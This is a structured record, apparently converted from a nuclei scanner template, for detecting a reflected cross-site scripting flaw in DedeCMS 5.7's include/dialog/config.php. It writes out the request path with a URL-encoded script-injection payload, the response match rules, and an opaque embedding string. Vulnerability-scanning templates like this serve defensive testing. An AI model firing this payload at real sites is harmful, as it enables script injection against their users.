# Slot: 5cee05b1c1a35ccb
## Domain
security/nuclei/high

## Invariant
DedeCMS 5.7 - Cross-Site Scripting

## Context
tags: dedecms, xss, vuln
cwe: CWE-80
provenance: nuclei-templates/http/vulnerabilities/dedecms/dedecms-config-xss.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/include/dialog/config.php?adminDirHand=%3C%2Fscript%3E%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E']

## Gate
- word part=body values=["location='../../</script><script>alert(document.domain)</script>"] cond=or
- word part=header values=['text/html'] cond=or
- status part=body values=[200] cond=or

## Embedding
4fYF+Br47gPo/Qz9DA0O/OohDfkVDf3k7hAT+fzUCfD//QQA/f8DFA4F9gH69fME9wUcA/wG/wANAvQQ/QDPFwIT/PXwCwUE+yAJEPzrA/f5AvP1BAQEERIF7u8gAub6Fvz2f+8H+P8N/PDnCQoD9hPcANz1CAAE/vwOAg4O8BX1A/gABwoDCRD+DPT4///4BQ/rDP3+/CPz9vUSC/kB+wf6ATQL2PQR+vbw+P3s9PEGAwIQAfTxIQD57P8CB/D0AvoHBP0HCewrHPoM5/sD8AIA7goQ9esCAxwPCe0K7YTv7gDs7wz0ABMfCPfOAwAU5QIM/u/59AEFLgsT8wMEFOcPCwAPEwn4//7lEPT39xbzAhTxD/cP6v39AwYG9uwK8gTzIfkAIgP7CxTp+vIIEgQU/gMQ9gMW/PPt6vkW9qf4GA7u9Bfr4/8EEvT4/yAJ+P4C+v83Hf8T9B8LBQIGBwkAAwb1FwjtCfD0APAO/Rb5+Q7q/xUIA+oC9gMBAwTs

## Metadata
- source: marked
- severity: high
